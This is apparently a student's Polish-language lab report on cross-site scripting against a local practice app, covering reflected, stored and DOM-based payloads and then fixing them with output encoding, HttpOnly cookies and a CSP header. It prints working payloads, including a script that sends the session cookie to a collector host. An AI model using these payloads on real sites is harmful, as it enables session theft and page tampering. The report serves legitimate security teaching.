# Zad 1

### Adres z ladunkiem
```text
http://127.0.0.1:8080/szukaj?q=)<script>document.body.style.backgroundColor='red';document.title='XSS-odbity';</script>
```
### numer wiersza z bledem
nr wiersza:37
```text
linijka: html += "<h1>Wyniki wyszukiwania dla: " + fraza + "</h1><ul>"
```

### fragment html odpowiedzi
fragment html przed:
```text
<!doctype html><meta charset='utf-8'><title>Szukaj</title><h1>Wyniki wyszukiwania dla: )<script>document.body.style.backgroundColor='red';document.title='XSS-odbity';</script></h1><ul></ul><p><a href='/'>Powrót</a></p>
```

fragment html po:
```text
<!doctype html><meta charset='utf-8'><title>Szukaj</title><h1>Wyniki wyszukiwania dla: )&lt;script&gt;document.body.style.backgroundColor=&#x27;red&#x27;;document.title=&#x27;XSS-odbity&#x27;;&lt;/script&gt;</h1><ul></ul><p><a href='/'>Powrót</a></p>
```

### wnioski
Kodowanie wyjścia jest lepsze od usuwania słowa script, ponieważ chroni przed innymi wektorami ataku bez użycia tego tagu i pozwala użytkownikom na  wyszukiwanie słowa script



# Zad 2:

### tresc ladunku:
```text
<script>fetch('http://localhost:8081/?c=' + document.cookie);</script>
```

### wpis ze zbieracza:
zbieracz-1  | ZEBRANO: /?c=session=eyJ1enl0a...

po zmianie:
zbieracz-1  | ZEBRANO: /?c=


### wyniki kroku 3:
```text
http://127.0.0.1:8080/notatka
HTTP/1.1 200 OK
<h1>Notatka użytkownika anna</h1>
<p>Prywatna notatka Anny: kod do szafki w pracowni 4721 (fikcyjny).</p>
```

### naglowki set cookie:

przed:

Set-Cookie: session=eyJ1enl0a...; Path=/

po:

Set-Cookie: session=eyJ1enl0a...; HttpOnly; Path=/

### wnioski

HttpOnly nie usuwa podatności XSS ponieważ blokuje jedynie odczyt ciasteczka przez skrypt, ale nie blokuje samego wstrzyknięcia i wykonania złośliwego kodu, który wciąż może na przykład zmieniać wygląd strony lub wykonywać akcje z uprawnieniami ofiary

# Zad 3

### ladunki
```text
Odbity:
/szukaj?q=<script>document.body.style.backgroundColor='red';document.title='XSS-odbity';</script> 
Przed: Tło czerwone
Po: Wyświetlone jako tekst
```
```text
Zapisany:
<script>fetch('http://localhost:8081/?c=' + document.cookie);</script> 
Przed: Ciasteczko kradzione przez zbieracz
Po: Zablokowane i wyświetlone jako tekst
```
```text
DOM:
/podglad#<img src=x onerror="document.title='XSS-DOM'"> 
Przed: Zmiana tytułu karty
Po: Wyświetlone jako tekst
```

### naglowek CSP:
Content-Security-Policy: default-src 'self'; script-src 'self'; object-src 'none'; base-uri 'self'

### wynik testu tekstu:
```text
<li><b>student</b>: Zażółć gęślą jaźń: &lt;b&gt;pogrubienie&lt;/b&gt; &amp; &#34;cudzysłów&#34; &#39;apostrof&#39;</li>
```

### wnioski
CSP jest tylko dodatkową warstwą ochrony ograniczającą np skrypty inline oraz obce źródła, ale nie zastępuje kodowania wyjścia, ponieważ bez kodowania ładunek wciąż może zepsuć widok dokumentu, podmienić formularze lub style CSS na stronie